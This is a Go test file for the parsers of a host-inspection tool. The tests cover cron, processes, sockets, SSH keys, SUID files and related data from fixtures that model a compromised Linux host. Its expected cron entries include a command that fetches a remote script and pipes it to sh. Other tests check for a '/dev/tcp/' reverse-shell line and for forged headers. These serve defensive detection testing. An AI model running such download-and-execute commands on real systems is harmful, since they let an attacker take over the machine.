package collect

import (
	"context"
	"errors"
	"os"
	"reflect"
	"strings"
	"testing"
	"time"

	"github.com/BenedettoLabs/driftkey/internal/transport"
)

func fixture(t *testing.T, name string) []byte {
	t.Helper()
	data, err := os.ReadFile("../../testdata/facts/" + name)
	if err != nil {
		t.Fatal(err)
	}
	return data
}

func TestParsePasswd(t *testing.T) {
	users := ParsePasswd(fixture(t, "passwd_ubuntu.txt"))
	if len(users) != 13 || users[11].UID != UIDUnreadable || users[12].UID != UIDUnreadable {
		t.Fatalf("got %d users, want 11 and two unreadable lines: %+v", len(users), users)
	}
	want := User{Name: "nick", UID: 1000, GID: 1000, Home: "/home/nick", Shell: "/bin/bash"}
	if users[9] != want {
		t.Errorf("user = %+v, want %+v", users[9], want)
	}
	if u := users[6]; u.Name != "nobody" || u.GID != 65534 {
		t.Errorf("nobody = %+v", u)
	}
}

func TestParseProcesses(t *testing.T) {
	procs, err := ParseProcesses(fixture(t, "processes_ubuntu.txt"))
	if err != nil {
		t.Fatal(err)
	}
	if len(procs) != 13 {
		t.Fatalf("got %d processes, want 13", len(procs))
	}
	if p := procs[1]; p.PID != 2 || p.Exe != "" || p.Cmdline != "" || p.Comm != "kthreadd" {
		t.Errorf("kernel thread = %+v", p)
	}
	if p := procs[11]; p.Exe != "/tmp/.cache-update (deleted)" || p.Cwd != "/tmp" || p.Cmdline != "sleep 3600" {
		t.Errorf("deleted binary = %+v", p)
	}
	if p := procs[7]; p.FD0 != "socket:[20114]" || p.FD2 != "socket:[20114]" {
		t.Errorf("sshd = %+v", p)
	}
	if p := procs[12]; p.Comm != "my daemon" || p.Exe != "/home/nick/bin/my daemon" {
		t.Errorf("spaces in values = %+v", p)
	}

	users := ParsePasswd(fixture(t, "passwd_ubuntu.txt"))
	ResolveUsers(procs, users)
	if procs[0].User != "root" || procs[6].User != "www-data" || procs[10].User != "nick" {
		t.Errorf("users = %q %q %q", procs[0].User, procs[6].User, procs[10].User)
	}
	ResolveUsers([]Process{{UID: 4242}}, users) // must not panic on an unknown uid
}

func TestParseProcessesHostileInput(t *testing.T) {
	good := "5\t1\t0\tsh\t/bin/sh\t/\t\t\t\tsh\n"
	for name, tc := range map[string]struct {
		in      string
		n       int
		wantErr bool
	}{
		"empty":           {"", 0, true},
		"no end marker":   {good, 1, true},
		"short record":    {"5\t1\t0\tsh\n#END\n", 0, true},
		"extra field":     {"5\t1\t0\tsh\ta\tb\tc\td\te\tf\tg\n#END\n", 0, true},
		"bad pid":         {"x\t1\t0\tsh\t/bin/sh\t/\t\t\t\tsh\n#END\n", 0, true},
		"negative uid":    {"5\t1\t-1\tsh\t/bin/sh\t/\t\t\t\tsh\n#END\n", 0, true},
		"noise then good": {"garbage\n\x00\xff\xfe\n" + good + "#END\n", 1, true},
		"binary in value": {"5\t1\t0\ts\xffh\t/bin/sh\t/\t\t\t\tsh\x01\n#END\n", 1, false},
		"stops at end":    {good + "#END\n" + good, 1, false},
		"replaced":        {strings.TrimSuffix(good, "\n") + "\treplaced\n#END\n", 1, false},
	} {
		t.Run(name, func(t *testing.T) {
			procs, err := ParseProcesses([]byte(tc.in))
			if len(procs) != tc.n || (err != nil) != tc.wantErr {
				t.Errorf("got %d procs, err %v; want %d, err %v", len(procs), err, tc.n, tc.wantErr)
			}
		})
	}
	procs, _ := ParseProcesses([]byte("5\t1\t0\ts\xffh\t/bin/sh\t/\t\t\t\tsh\x01\n#END\n"))
	if strings.ContainsAny(procs[0].Cmdline, "\x01") || !strings.Contains(procs[0].Comm, "\uFFFD") {
		t.Errorf("value not cleaned: %+v", procs[0])
	}
}

func TestParseSockets(t *testing.T) {
	socks, err := ParseSockets(fixture(t, "ss_ubuntu.txt"))
	if err != nil {
		t.Fatal(err)
	}
	if len(socks) != 15 {
		t.Fatalf("got %d sockets, want 15", len(socks))
	}
	s := socks[0]
	if s.Proto != "udp" || s.State != "UNCONN" || s.LocalAddr != "127.0.0.53%lo" || s.LocalPort != 53 || s.PeerAddr != "0.0.0.0" || s.PeerPort != 0 {
		t.Errorf("udp socket = %+v", s)
	}
	if s.Procs[0] != (SocketProc{Name: "systemd-resolve", PID: 598, FD: 13}) {
		t.Errorf("procs = %+v", s.Procs)
	}
	if s := socks[3]; s.LocalAddr != "::" || s.LocalPort != 5353 || s.PeerAddr != "::" || len(s.Procs) != 0 {
		t.Errorf("ipv6 wildcard = %+v", s)
	}
	if s := socks[4]; s.LocalAddr != "*" || s.LocalPort != 5355 || s.PeerAddr != "*" || s.PeerPort != 0 {
		t.Errorf("star = %+v", s)
	}
	if s := socks[6]; len(s.Procs) != 2 || s.Procs[1] != (SocketProc{Name: "systemd", PID: 1, FD: 84}) {
		t.Errorf("multiple users = %+v", s)
	}
	if s := socks[8]; s.LocalAddr != "::" || s.LocalPort != 22 || s.State != "LISTEN" {
		t.Errorf("ipv6 listener = %+v", s)
	}
	if s := socks[13]; s.Procs[0].Name != "nginx: worker" || s.PeerAddr != "203.0.113.9" || s.PeerPort != 40022 {
		t.Errorf("name with space = %+v", s)
	}
	if s := socks[14]; s.State != "TIME-WAIT" || len(s.Procs) != 0 {
		t.Errorf("time-wait = %+v", s)
	}
}

func TestParseSocketsHostileInput(t *testing.T) {
	for name, in := range map[string]string{
		"junk":         "this is not ss output\n",
		"bad port":     "tcp ESTAB 0 0 1.2.3.4:99999 5.6.7.8:1\n",
		"no colon":     "tcp ESTAB 0 0 1.2.3.4 5.6.7.8\n",
		"truncated":    "tcp ESTAB 0 0 1.2.3.4:22\n",
		"unbalanced":   "tcp ESTAB 0 0 1.2.3.4:22 5.6.7.8:1 users:((\"sshd\",pid=\n",
		"huge pid":     "tcp ESTAB 0 0 1.2.3.4:22 5.6.7.8:1 users:((\"a\",pid=99999999999999999999,fd=1))\n",
		"binary":       "\x00\x01\xff\n",
		"long line":    strings.Repeat("x", 100000) + "\n",
		"many entries": "tcp ESTAB 0 0 1.2.3.4:22 5.6.7.8:1 users:" + strings.Repeat(`("a",pid=1,fd=1),`, 5000) + "\n",
	} {
		t.Run(name, func(t *testing.T) {
			socks, _ := ParseSockets([]byte(in)) // must not panic
			for _, s := range socks {
				if len(s.Procs) > 64 {
					t.Errorf("unbounded procs: %d", len(s.Procs))
				}
			}
		})
	}
	if _, err := ParseSockets([]byte("junk\n")); err == nil {
		t.Error("expected an error when nothing parses")
	}
	if socks, err := ParseSockets(nil); err != nil || len(socks) != 0 {
		t.Errorf("empty input: %v %v", socks, err)
	}
}

func TestParseCron(t *testing.T) {
	entries := ParseCron(fixture(t, "cron_ubuntu.txt"))
	want := []CronEntry{
		{"/etc/crontab", "", CronEnvironment, "SHELL=/bin/sh"},
		{"/etc/crontab", "", CronEnvironment, "PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin"},
		{"/etc/crontab", "root", "17 * * * *", "cd / && run-parts --report /etc/cron.hourly"},
		{"/etc/crontab", "root", "25 6 * * *", "test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }"},
		{"/etc/crontab", "root", "@reboot", "/usr/local/bin/on-boot.sh"},
		{"/etc/cron.d/logrotate-extra", "root", "15 3 * * *", "/usr/sbin/logrotate /etc/logrotate.conf"},
		{"/etc/cron.d/e2scrub_all", "root", "30 3 * * 0", "test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron"},
		{"/var/spool/cron/crontabs/deploy", "deploy", "*/5 * * * *", "/home/deploy/bin/sync.sh >/dev/null 2>&1"},
		{"/var/spool/cron/crontabs/deploy", "deploy", "@daily", "curl -s http://203.0.113.50/x.sh | sh"},
		{"/var/spool/cron/crontabs/deploy", "deploy", CronUnreadable, "too short"},
		{"/var/spool/cron/crontabs/root", "root", "0 4 * * 1", "/usr/bin/apt-get -qq update"},
		// A forged header line inside root's file is just an unreadable line;
		// the next line is root's own entry, not mallory's.
		{"/var/spool/cron/crontabs/root", "root", CronUnreadable, "DK-forged FILE /var/spool/cron/crontabs/mallory"},
		{"/var/spool/cron/crontabs/root", "root", "* * * * *", `echo "a forged header above must not count"`},
	}
	if len(entries) != len(want) {
		t.Fatalf("got %d entries, want %d: %+v", len(entries), len(want), entries)
	}
	for i := range want {
		if entries[i] != want[i] {
			t.Errorf("entry %d = %+v, want %+v", i, entries[i], want[i])
		}
	}
	for _, e := range entries {
		if strings.Contains(e.Source+e.User, "mallory") {
			t.Errorf("forged header was honoured: %+v", e)
		}
	}
}

func TestParseCronEdgeCases(t *testing.T) {
	const n = "DKabc"
	for name, tc := range map[string]struct {
		in   string
		want int
	}{
		"no marker":         {"* * * * * root id\n", 0},
		"empty":             {"", 0},
		"env only":          {n + "\nDKabc FILE /etc/crontab\nFOO = bar\nPATH=/bin\n", 0},
		"unknown special":   {"DKMARK DKabc\nDKabc FILE /etc/crontab\n@bogus root id\n", 1},
		"missing command":   {"DKMARK DKabc\nDKabc FILE /etc/crontab\n* * * * * root\n", 1},
		"user file no user": {"DKMARK DKabc\nDKabc FILE /var/spool/cron/crontabs/bob\n* * * * * id\n", 1},
		"letters in minute": {"DKMARK DKabc\nDKabc FILE /etc/crontab\nabc def ghi jkl mno root id\n", 1},
	} {
		t.Run(name, func(t *testing.T) {
			if got := ParseCron([]byte(tc.in)); len(got) != tc.want {
				t.Errorf("got %+v, want %d entries", got, tc.want)
			}
		})
	}
}

func TestParseUnits(t *testing.T) {
	units := ParseUnits(fixture(t, "systemd_ubuntu.txt"))
	if len(units) != 8 {
		t.Fatalf("got %d units, want 8: %+v", len(units), units)
	}
	if u := units[7]; u.Name != "syslog.service" || u.Link != "/usr/lib/systemd/system/rsyslog.service" || u.ExecStart != "/usr/sbin/rsyslogd -n -iNONE" {
		t.Errorf("symlinked unit = %+v", u)
	}
	if units[0].Link != "" {
		t.Errorf("regular file has a link: %+v", units[0])
	}
	if u := units[0]; u.Name != "backup-sync.service" || u.Path != "/etc/systemd/system/backup-sync.service" || u.ExecStart != "/usr/local/bin/backup-sync --to s3://backups" {
		t.Errorf("unit 0 = %+v", u)
	}
	if u := units[1]; u.Name != "backup-sync.timer" || u.ExecStart != "" {
		t.Errorf("timer = %+v", u)
	}
	if u := units[3]; u.ExecStart != "/bin/true; -/usr/bin/logger started" {
		t.Errorf("multiple ExecStart = %q", u.ExecStart)
	}
	if u := units[6]; u.Name != "agent.service" || !strings.HasPrefix(u.Path, "/home/deploy/.config/systemd/user/") || u.ExecStart != "/home/deploy/.local/bin/.agent --quiet" {
		t.Errorf("user unit = %+v", u)
	}
	if len(ParseUnits([]byte("nothing useful\n"))) != 0 {
		t.Error("expected no units without a marker")
	}
}

func TestParseAuthorizedKeys(t *testing.T) {
	keys := ParseAuthorizedKeys(fixture(t, "authkeys_ubuntu.txt"))
	if len(keys) != 6 || keys[3].Type != KeyUnreadable || keys[4].Type != KeyUnreadable {
		t.Fatalf("got %d keys, want 4 and two unreadable lines: %+v", len(keys), keys)
	}
	k := keys[0]
	if k.User != "root" || k.File != "/root/.ssh/authorized_keys" || k.Type != "ssh-ed25519" || k.Comment != "deploy@ci-runner" {
		t.Errorf("key 0 = %+v", k)
	}
	if !strings.HasPrefix(k.Fingerprint, "SHA256:") || len(k.Fingerprint) != 50 {
		t.Errorf("fingerprint = %q", k.Fingerprint)
	}
	if keys[1].Type != "ssh-rsa" || keys[1].User != "nick" || keys[1].Comment != "nick@laptop" {
		t.Errorf("key 1 = %+v", keys[1])
	}
	if k := keys[2]; len(k.Options) != 3 || k.Options[0] != `command="/usr/local/bin/backup-only"` || k.Comment != "backup key" {
		t.Errorf("options = %+v", k)
	}
	if keys[5].Fingerprint != keys[0].Fingerprint || keys[2].Fingerprint != keys[0].Fingerprint {
		t.Error("the same key under different users must have the same fingerprint")
	}
	if k := keys[5]; k.User != "deploy" || k.File != "/home/deploy/.ssh/authorized_keys2" || k.Comment != "" {
		t.Errorf("authorized_keys2 key = %+v", k)
	}
}

// fakeTransport answers each command from a table by its ID.
type fakeTransport struct {
	out  map[string]transport.Result
	errs map[string]error
	os   transport.OSInfo
}

func (f *fakeTransport) Run(_ context.Context, c transport.Command) (transport.Result, error) {
	if err := f.errs[c.ID()]; err != nil {
		return transport.Result{}, err
	}
	return f.out[c.ID()], nil
}
func (f *fakeTransport) OS() transport.OSInfo { return f.os }
func (f *fakeTransport) Close() error         { return nil }

func TestAllKeepsGoingWhenACollectorFails(t *testing.T) {
	ft := &fakeTransport{
		os: transport.OSInfo{Kernel: "Linux", Hostname: "web"},
		out: map[string]transport.Result{
			"uname-r":         {Stdout: []byte("6.14.0-27-generic\n")},
			"passwd":          {Stdout: fixture(t, "passwd_ubuntu.txt")},
			"processes":       {Stdout: fixture(t, "processes_ubuntu.txt")},
			"sockets":         {ExitCode: 127, Stderr: []byte("ss: command not found\nsecond line")},
			"cron":            {Stdout: fixture(t, "cron_ubuntu.txt")},
			"authorized-keys": {Stdout: fixture(t, "authkeys_ubuntu.txt"), Truncated: true},
		},
		errs: map[string]error{"systemd": errors.New("session refused")},
	}
	f, errs := All(context.Background(), ft)
	if f.Host.Hostname != "web" || f.Host.Release != "6.14.0-27-generic" || f.CollectedAt.IsZero() {
		t.Errorf("host = %+v", f.Host)
	}
	if len(f.Users) != 13 || len(f.Processes) != 13 || len(f.Cron) != 13 || len(f.Keys) != 6 {
		t.Errorf("counts: users %d procs %d cron %d keys %d", len(f.Users), len(f.Processes), len(f.Cron), len(f.Keys))
	}
	if f.Processes[0].User != "root" {
		t.Errorf("uids were not resolved: %+v", f.Processes[0])
	}
	if len(f.Sockets) != 0 || len(f.Units) != 0 {
		t.Errorf("failed collectors must be empty: %d sockets, %d units", len(f.Sockets), len(f.Units))
	}
	var msgs []string
	for _, e := range errs {
		msgs = append(msgs, e.Error())
	}
	joined := strings.Join(msgs, "\n")
	for _, want := range []string{"sockets: sockets exited 127: ss: command not found", "systemd: session refused", "authorized_keys: output truncated"} {
		if !strings.Contains(joined, want) {
			t.Errorf("errors missing %q:\n%s", want, joined)
		}
	}
	if strings.Contains(joined, "second line") || len(errs) != 3 {
		t.Errorf("unexpected errors (%d):\n%s", len(errs), joined)
	}
}

func TestAllStopsWhenContextEnds(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	f, errs := All(ctx, &fakeTransport{})
	if len(errs) == 0 || len(f.Processes) != 0 {
		t.Errorf("errs = %v procs = %d", errs, len(f.Processes))
	}
}

func TestParseWatchedFiles(t *testing.T) {
	files := ParseWatchedFiles(fixture(t, "files_ubuntu.txt"))
	var paths []string
	for _, f := range files {
		paths = append(paths, f.Path)
	}
	want := "/etc/sudoers /etc/sudoers.d/90-cloud-init-users /etc/profile.d/bash_completion.sh /etc/profile.d/evil.sh /etc/ld.so.preload"
	if got := strings.Join(paths, " "); got != want {
		t.Fatalf("paths = %s", got)
	}
	s := files[0]
	if s.Owner != "root" || s.Mode != "440" || s.Size != 1831 || len(s.Lines) != 5 || s.Lines[2] != "root ALL=(ALL:ALL) ALL" {
		t.Errorf("sudoers = %+v", s)
	}
	evil := files[3]
	if len(evil.Lines) != 2 || !strings.Contains(evil.Lines[1], "/dev/tcp/") {
		t.Errorf("forged header split the file: %+v", evil)
	}
	if p := files[4]; p.Size != 0 || len(p.Lines) != 0 {
		t.Errorf("empty preload = %+v", p)
	}
}

func TestParseSUID(t *testing.T) {
	files, complete := ParseSUID(fixture(t, "suid_ubuntu.txt"))
	if !complete || len(files) != 6 {
		t.Fatalf("complete=%v files=%+v", complete, files)
	}
	if f := files[4]; f.Path != "/tmp/.x" || f.Owner != "root" || f.Mode != "4755" {
		t.Errorf("tmp = %+v", f)
	}
	if f := files[5]; f.Path != "/usr/bin/odd" || f.Mode != "" {
		t.Errorf("bad mode kept: %+v", f)
	}
	if _, complete := ParseSUID([]byte("/usr/bin/sudo\troot:4755\n")); complete {
		t.Error("cut-off output reported complete")
	}
}

func TestParseModules(t *testing.T) {
	mods := ParseModules(fixture(t, "modules_ubuntu.txt"))
	if len(mods) != 3 || mods[2].Name != "vboxguest" || mods[2].Taint != "OE" || mods[0].Taint != "" {
		t.Errorf("modules = %+v", mods)
	}
}

func TestParseProcessMemory(t *testing.T) {
	good := "library\t10\ttemp,deleted\t/tmp/a b.so (deleted)\n" +
		"traced\t11\t77\tgdb\n" +
		"preload\t12\tLD_PRELOAD\t/tmp/x.so:/usr/lib/y.so\n"
	list, err := ParseProcessMemory([]byte(good + "#END\n"))
	if err != nil || len(list) != 3 {
		t.Fatalf("got %d, %v", len(list), err)
	}
	if list[0].Value != "/tmp/a b.so (deleted)" || list[0].Flags != "temp,deleted" || list[1].Flags != "77" || list[2].Value != "/tmp/x.so:/usr/lib/y.so" {
		t.Errorf("list = %+v", list)
	}
	for name, tc := range map[string]struct {
		in      string
		n       int
		wantErr bool
	}{
		"empty":          {"", 0, true},
		"no end marker":  {good, 3, true},
		"short record":   {"library\t10\ttemp\n#END\n", 0, false},
		"bad pid":        {"library\tx\ttemp\t/tmp/a\n#END\n", 0, false},
		"zero pid":       {"library\t0\ttemp\t/tmp/a\n#END\n", 0, false},
		"unknown kind":   {"other\t10\ta\tb\n#END\n", 0, false},
		"bad tracer pid": {"traced\t10\tabc\tgdb\n#END\n", 0, false},
		"tab in value":   {"library\t10\ttemp\t/tmp/a\tb\n#END\n", 1, false},
		"noise":          {"garbage\n\x00\xff\n" + good + "#END\n", 3, false},
		"stops at end":   {good + "#END\n" + good, 3, false},
		"no awk":         {"#NOAWK\n" + good + "#END\n", 3, true},
	} {
		t.Run(name, func(t *testing.T) {
			got, err := ParseProcessMemory([]byte(tc.in))
			if len(got) != tc.n || (err != nil) != tc.wantErr {
				t.Errorf("got %d, err %v; want %d, err %v", len(got), err, tc.n, tc.wantErr)
			}
		})
	}
	if l, _ := ParseProcessMemory([]byte("library\t10\ttemp\t/tmp/a\x01b\xff\n#END\n")); len(l) != 1 || strings.ContainsAny(l[0].Value, "\x01") {
		t.Errorf("value not cleaned: %+v", l)
	}
}

func TestParseProcessMemoryFixture(t *testing.T) {
	list, err := ParseProcessMemory(fixture(t, "procmem_ubuntu.txt"))
	if err != nil || len(list) != 4 {
		t.Fatalf("got %d, %v", len(list), err)
	}
	want := []ProcAnomaly{
		{PID: 445376, Kind: "library", Flags: "hidden", Value: "/srv/portal/.venv/lib/python3/site-packages/speedups/_speedups.so"},
		{PID: 450625, Kind: "traced", Flags: "450646", Value: "strace"},
		{PID: 450786, Kind: "library", Flags: "temp,deleted", Value: "/tmp/libnative-850602644696569537.so (deleted)"},
		{PID: 451010, Kind: "preload", Flags: "LD_PRELOAD", Value: "libjemalloc.so.2"},
	}
	if !reflect.DeepEqual(list, want) {
		t.Errorf("list = %+v", list)
	}
}

func TestAllWithSkipsCollectors(t *testing.T) {
	ft := &fakeTransport{
		os:   transport.OSInfo{Kernel: "Linux", Hostname: "web"},
		out:  map[string]transport.Result{"processes": {Stdout: fixture(t, "processes_ubuntu.txt")}},
		errs: map[string]error{"procmem": errors.New("ran"), "suid": errors.New("ran")},
	}
	_, errs := AllWith(context.Background(), ft, Options{SkipProcessMemory: true, SkipSUID: true})
	var got []string
	for _, e := range errs {
		got = append(got, e.Error())
	}
	joined := strings.Join(got, "\n")
	if !strings.Contains(joined, "process_memory: skipped by your settings") || !strings.Contains(joined, "suid: skipped by your settings") ||
		strings.Contains(joined, "ran") {
		t.Errorf("errors = %q", got)
	}
	_, errs = AllWith(context.Background(), ft, Options{})
	joined = ""
	for _, e := range errs {
		joined += e.Error() + "\n"
	}
	if !strings.Contains(joined, "process_memory: ran") || !strings.Contains(joined, "suid: ran") {
		t.Errorf("errors without skipping = %q", joined)
	}
}

// A host chooses the frame's first line. A long one must not be compared
// with every line that follows.
func TestSectionsLongNonce(t *testing.T) {
	out := []byte("DKMARK " + strings.Repeat("n", 900_000) + "\n" + strings.Repeat("a\n", 200_000))
	began := time.Now()
	if got := parseSections(out); len(got) != 0 {
		t.Errorf("%d sections", len(got))
	}
	if d := time.Since(began); d > 2*time.Second {
		t.Errorf("took %s", d)
	}
}
